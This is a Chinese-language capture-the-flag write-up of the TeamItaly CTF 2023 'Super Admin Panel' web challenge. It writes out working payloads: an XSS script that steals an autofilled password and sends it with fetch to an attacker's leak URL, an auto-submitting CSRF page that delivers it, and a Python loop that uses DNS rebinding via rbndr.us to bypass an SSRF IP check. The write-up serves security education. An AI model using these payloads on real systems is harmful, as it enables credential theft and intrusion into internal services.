# Super Admin Panel — Writeup

## 题目信息
- 比赛：TeamItaly CTF 2023
- 类别：web
- 分值：500（官方记录 30 solves）
- 作者：Jacopo Di Pumpo <@shishcat>
- 官方 writeup：https://github.com/TeamItaly/TeamItalyCTF-2023/blob/master/SuperAdminPanel/README.md
- CTFtime：https://ctftime.org/writeup/37951

## 题目描述
> Try to hack our new and improved super admin panel!
> There is a special surprise for you available at 127.0.0.1:1337!

题目由两部分组成：
1. 一个登录式 admin panel（Express 应用，监听 80 端口）
2. 一个内部的 flag server（监听 `127.0.0.1:1337`，只在本地可达，返回 flag）
3. 一个 admin bot（headless 浏览器），玩家可以提交一个 URL 让 bot 访问

最终目标：让 admin panel 去请求 `127.0.0.1:1337` 拿到 flag。难点在于：
- 不知道登录密码（服务端用 SHA256 比对，无法爆破）
- admin panel 的 SSRF 功能会校验目标 IP，禁止访问私网

解题分为两大阶段：
- **阶段一：XSS + 浏览器自动填充窃取**——通过 admin bot 触发 XSS，偷走被自动填充进表单的管理员密码。
- **阶段二：SSRF + DNS Rebinding**——登录后利用 admin panel 的"请求任意 URL"功能，配合 DNS rebinding 绕过 IP 校验，访问 `127.0.0.1:1337` 取 flag。

---

## 关键源码分析

### flagserver.js（本地 flag 服务）
```js
import express from "express"
export async function startFlagserver(){
    const app = express();
    app.get('/', (req, res) => {
        return res.send(process.env.FLAG || "***REDACTED***");
    })
    app.listen(1337, '127.0.0.1', () => { console.log(`Flagserver on :1337`) })
}
```
flag server 只监听 `127.0.0.1:1337`，外部不可直达，必须借助 admin panel 的 SSRF 才能访问。

### adminpanel.js — 登录与 XSS 注入点
密码登录逻辑（核心）：
```js
const PASSWORD = process.env.PASSWORD || 'fake_password';
const sha256 = data => crypto.createHash('sha256').update(data).digest('hex');

function checkVCred(w){
    if(!w) return true;                       // 空密码 → 视为未登录
    return sha256(w) !== sha256(PASSWORD);     // 比对 SHA256
}

app.use("/panel", (req, res, next) => {
    if(!req.cookies.passw || checkVCred(req.cookies.passw)){
        ...
        if(checkVCred(Buffer.from(req.body.password, 'base64').toString('utf8'))){
            // ★★★ XSS 注入点 ★★★
            return front(res, `Wrong password: ${Buffer.from(req.body.password, 'base64')}`);
        }
        return res.cookie("passw", Buffer.from(req.body.password, 'base64').toString('utf8'),
                          { maxAge: 900000, httpOnly: true }).redirect("/panel");
    } else {
        return next();   // 已登录 → 进入 panel
    }
})
```
要点：
- 密码以 **base64** 编码提交，服务端解码后比对 SHA256（服务端校验是安全的，无法绕过）。
- 当密码错误时，解码后的明文**未经任何转义**直接拼进 HTML 的 `info` 区块：
  ```js
  let front = (res, info)=>{
      let data = info ? `<div ...>${info}</div>` : "";
      return res.send(`<html>... ${data} ...</html>`)
  };
  ```
  这就是 **XSS 漏洞**：把任意 HTML/JS base64 编码后放进 `password` 字段提交，即可在登录页执行。
- 登录成功后会设置 `passw` cookie（httpOnly），之后访问 `/panel` 即处于登录态。

登录页渲染的表单里有一个特殊的空按钮（解题关键）：
```html
<button id="pwn" ... type="button">&nbsp;</button>
```
这个 `#pwn` 按钮没有绑任何行为，但会被 admin bot 点击（见下文）。

### adminpanel.js — SSRF 与 IP 校验
登录后可调用 panel 的"测试网站"功能（SSRF）：
```js
app.post("/panel", async (req, res) => {
    if(!req.body.link) return panel(res);
    try {
        let x = new URL(req.body.link);
        if(x.hostname === "localhost") throw "Invalid IP";                 // ① 拦截字面量 "localhost"
        let ip = await dns.promises.resolve(x.hostname);                   // ② DNS 解析
        if(ipaddr.parse(ip[0]).range() === "private") throw "Invalid IP";  // ③ 只拦截 "private" 段
        return panel(res, `Content: ${await (await fetch(req.body.link, {timeout: 2000})).text()}`);
    } catch (e) {
        return panel(res, "Hackers not allowed");
    }
});
```
**核心漏洞（阶段二）**：第 ③ 步只判断 `range() === "private"`。而 `ipaddr.js` 库的 `IPv4.SpecialRanges` 把地址段细分如下：
```js
loopback: [[new IPv4([127, 0, 0, 0]), 8]],          // 127.0.0.0/8 → "loopback"
'private': [                                         // 只有这三段算 "private"
    [new IPv4([10, 0, 0, 0]), 8],
    [new IPv4([172, 16, 0, 0]), 12],
    [new IPv4([192, 168, 0, 0]), 16]
],
linkLocal: [[new IPv4([169, 254, 0, 0]), 16]],
...
```
也就是说 `127.0.0.1` 的 range 是 **`"loopback"`**，**不是** `"private"`，因此**直接绕过第 ③ 步的校验**！作者忘记把 loopback（以及 linkLocal 等）一并拦截。这就是 SSRF 能打到 `127.0.0.1:1337` 的根因。

> 注意：第 ① 步拦截的是 `hostname === "localhost"`（字符串字面量），而 `127.0.0.1` 作为 IP 字面量或经 DNS 解析的域名并不等于字符串 `"localhost"`，所以也不受阻。

### pwm.js + /report — admin bot 行为
玩家通过页面的 "Report" 提交一个 URL，服务端把它发给 headless bot：
```js
app.post('/report', (req, res) => {
    ...
    fetch(REPORT_URL, {
        method: 'POST',
        body: JSON.stringify({
            actions: [
                {type: "request", url: req.body.url, method: "GET"},   // 1. 访问玩家 URL
                {type: "sleep", time: 2},                              // 2. 睡 2 秒
                {type: "click", element: "#pwn"},                     // 3. 第一次点 #pwn
                ...__trigger_browser_password_manager,                 // 4. 模拟自动填充
                {type: "click", element: "#pwn"}                       // 5. 第二次点 #pwn
            ],
            timeout: 10
        }), ...
    })
});
```
`pwm.js` 模拟浏览器密码管理器的自动填充：
```js
const PASSWORD = process.env.PASSWORD || 'fake_password';
export let __trigger_browser_password_manager = [
    {type: "request", url: "javascript:if(window.location.host!==\"127.0.0.1\")window.close()"},
    {type: "type", element: "#username", value: "admin",  delay: 0.001},
    {type: "type", element: "#password", value: PASSWORD, delay: 0.001},
];
```
关键点：
- bot **没有** 任何登录 cookie，也**不会**用账号密码登录，它只是把 `admin` / 真实密码"打字"进页面上的 `#username` / `#password` 输入框（模拟浏览器 autofill）。
- bot 会对 `#pwn` 按钮**点击两次**：第一次在自动填充**之前**，第二次在自动填充**之后**。

---

## 阶段一：XSS + 窃取自动填充的密码

### 思路
bot 会在某个页面上把真实密码"打"进 `#password` 框。如果我们能用 XSS 在那个页面挂一个 `#pwn` 的 click 监听器，当 bot 第二次点 `#pwn` 时（此时密码已被填入），就能读到 `#password.value` 并外带。

这正是 [GoSecure 提出的"通过 XSS 窃取浏览器 autofill 凭据"攻击](https://www.gosecure.net/blog/2022/06/29/did-you-know-your-browsers-autofill-credentials-could-be-stolen-via-cross-site-scripting-xss/) 的核心：浏览器自动填充后，输入框的 `.value` 可被页面内 JS 读取。

### XSS payload
```js
document.addEventListener("DOMContentLoaded", ()=>{
    const passwordInput = document.getElementById("password");
    document.getElementById("pwn").addEventListener("click", () => {
        const password = passwordInput.value;
        if(passwordInput.value == "") return;          // 第一次点击时密码框为空 → 跳过
        fetch("{LEAK_URL}?"+encodeURIComponent(password)); // 第二次点击（密码已填）→ 外带
    });
});
```
- `if(passwordInput.value == "") return;` 这一行非常关键：bot 第一次点 `#pwn` 时密码还没被填充，必须忽略；只有第二次点击（自动填充之后）才外带。
- `{LEAK_URL}` 是你自己控制的服务器（接收窃取到的密码）。

### 利用 CSRF 把 XSS 投递到登录页
直接访问 `/panel` 不带表单是不会触发 XSS 的，需要让 bot 访问一个我们控制的页面，该页面自动提交一个表单到 admin panel，把 XSS payload（base64 编码）放进 `password` 字段：

```html
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>1</title>
</head>
<body>
    <form action="{URL}/panel" method="post">
        <input type="hidden" name="username" value="admin">
        <input type="hidden" name="password" value="{JS_PAYLOAD_BASE64}">
    </form>
    <script>
        document.addEventListener('DOMContentLoaded', function() {
            document.querySelector('form').submit();
        });
    </script>
</body>
</html>
```
- `password` 字段的值是上面 JS payload 的 **base64**（因为服务端会用 `Buffer.from(password,'base64')` 解码后再拼进 HTML，解码后正好是 `<script>...</script>`）。
- 表单自动 submit → 跳转到 admin panel 的"Wrong password"页 → XSS 执行 → 在该页给 `#pwn` 挂上 click 监听。

### 完整时序（为什么能成功）
1. bot 访问你的 CSRF 页 → 表单自动提交 → 浏览器导航到 admin panel，渲染 `Wrong password: <XSS>` 页面 → **XSS 执行**，给 `#pwn` 绑定 click 监听器。
2. bot `sleep 2`。
3. bot **第一次** click `#pwn` → 监听器触发，但 `#password.value` 为空 → `return`，无事发生。
4. `__trigger_browser_password_manager`：把 `admin` 打进 `#username`、把真实 `PASSWORD` 打进 `#password`（模拟 autofill）。
5. bot **第二次** click `#pwn` → 监听器触发，此时 `#password.value` 已是真实密码 → `fetch("{LEAK_URL}?"+password)` 把密码发到你的服务器。

收到密码后，即可用它（base64 形式）设置 `passw` cookie 登录 panel，进入阶段二。

> 实战中需要一台公网可达的服务器来承接 `{LEAK_URL}`（可用 webhook.site、自建 nc/HTTP 等）。

---

## 阶段二：SSRF + DNS Rebinding 取 flag

### SSRF 校验回顾
登录后 POST `/panel` 带 `link` 参数即可让服务端请求该 URL 并回显内容。但服务端做了校验：
1. `hostname === "localhost"` → 拦截
2. `dns.resolve(hostname)` 解析
3. `ipaddr.parse(ip).range() === "private"` → 拦截

由于只拦截 `"private"`，而 `127.0.0.1` 属于 `"loopback"`，**理论上任何能解析到 127.0.0.1 的域名都能绕过**。

### 为什么用 DNS Rebinding（rbndr.us）
关键在于校验与实际请求之间存在 **TOCTOU（time-of-check / time-of-use）竞态**：
- 第 ② 步 `dns.promises.resolve(hostname)` 做了一次 DNS 查询（用于校验）
- 第 ③ 步通过后，`fetch(link)` 内部会**再做一次** DNS 解析（用于真正连接）

这两次解析是独立的。如果 TTL 足够低，第二次解析可能得到与第一次**不同**的 IP。

利用 [rbndr.us](http://rbndr.us) 服务：`7f000001.c0a80001.rbndr.us` 会在 `127.0.0.1`（`7f000001`）和 `192.168.0.1`（`c0a80001`）之间以低 TTL 交替返回。每次查询随机返回其一。

成功条件（两次解析都要落到 127.0.0.1）：
| 校验解析得到 | fetch 解析得到 | 结果 |
|---|---|---|
| 192.168.0.1（private） | — | 被拦截 → "Hackers not allowed" |
| 127.0.0.1（loopback，通过） | 192.168.0.1 | 连到 192.168.0.1:1337（无服务）→ 超时/异常 → "Hackers not allowed" |
| 127.0.0.1（loopback，通过） | 127.0.0.1 | **连到 flag server → 回显 flag！** |

约 1/4 概率成功，故需要循环重试，直到响应里出现 `Content: `。

### 利用脚本
```python
import requests, time

URL = "http://target:80"          # 题目 admin panel 地址
password = "STOLEN_PASSWORD"      # 阶段一窃取到的明文密码

while True:
    try:
        x = requests.post(URL + "/panel",
                          cookies={"passw": password},     # 用偷来的密码登录
                          data={"link": "http://7f000001.c0a80001.rbndr.us:1337/"},
                          timeout=2)
        if "Hackers not allowed" in x.text:
            print(".", end="", flush=True)        # 这次没中，继续
        if "Content: " in x.text:
            flag = x.text.split("Content: ")[1].split("<")[0]
            print(flag, end="\n", flush=True)     # 拿到 flag
            break
        time.sleep(0.2)
    except Exception:
        print("!", end="", flush=True)
```
- `cookies={"passw": password}`：阶段一偷到的明文密码直接当 cookie 值（服务端 `checkVCred` 会对其做 SHA256 比对，匹配即登录态）。注意 cookie 名是 `passw`，值是**明文密码**（不是 base64，base64 只在登录表单提交时用）。
- `link` 用 `7f000001.c0a80001.rbndr.us:1337`，靠 DNS rebinding 让校验与连接都落到 127.0.0.1。
- 命中后响应形如 `Content: <flag值>`，从中 split 出 flag。

> 备选：理论上任何始终解析到 127.0.0.1 的域名（如某些 nip.io/sslip.io 变体）也能直接绕过校验而无需 rebinding；但题目环境中 rbndr.us 的交替解析是官方验证可行的稳定方法，重试几次即可命中。

---

## 完整攻击链总结
1. 在自己服务器上准备：(a) 承接密码的 `{LEAK_URL}` 接口；(b) 投递 XSS 的 CSRF HTML 页（表单提交到 `/panel`，password 字段放 base64 编码的 XSS payload）。
2. 在 admin panel 的 "Report" 处提交该 CSRF 页 URL，触发 admin bot。
3. bot 自动提交表单 → 触发"Wrong password"XSS → `#pwn` 被挂上 click 监听 → bot 自动填充 `admin`/真实密码 → 第二次点 `#pwn` 时密码被外带到 `{LEAK_URL}`。
4. 用窃取到的密码作为 `passw` cookie 访问 `/panel`（登录态）。
5. 以 `http://7f000001.c0a80001.rbndr.us:1337/` 作为 `link` 反复 POST `/panel`，靠 DNS rebinding 绕过 IP 校验，命中后从 `Content: ` 提取 flag。

## 涉及技术点
- **反射型 XSS**（base64 解码后未转义直接拼入 HTML）
- **浏览器 autofill 凭据窃取**（GoSecure XSS + autofill 攻击，配合空按钮 + 两次点击时序）
- **CSRF**（跨站表单提交投递 XSS payload）
- **SSRF**（admin panel 的"请求任意 URL"功能）
- **IP 校验缺陷**（`ipaddr.js` 的 `range()==="private"` 漏判 loopback，127.0.0.1 直接绕过）
- **DNS Rebinding / TOCTOU**（rbndr.us 低 TTL 交替解析，使校验与连接解析到同一 127.0.0.1）

## Flag
`***REDACTED***`

## 参考
- 官方 writeup：https://github.com/TeamItaly/TeamItalyCTF-2023/blob/master/SuperAdminPanel/README.md
- CTFtime：https://ctftime.org/writeup/37951
- GoSecure autofill+XSS 攻击原文：https://www.gosecure.net/blog/2022/06/29/did-you-know-your-browsers-autofill-credentials-could-be-stolen-via-cross-site-scripting-xss/
- rbndr.us（DNS rebinding 服务）：http://rbndr.us
- ipaddr.js IPv4 SpecialRanges（loopback/private 分段）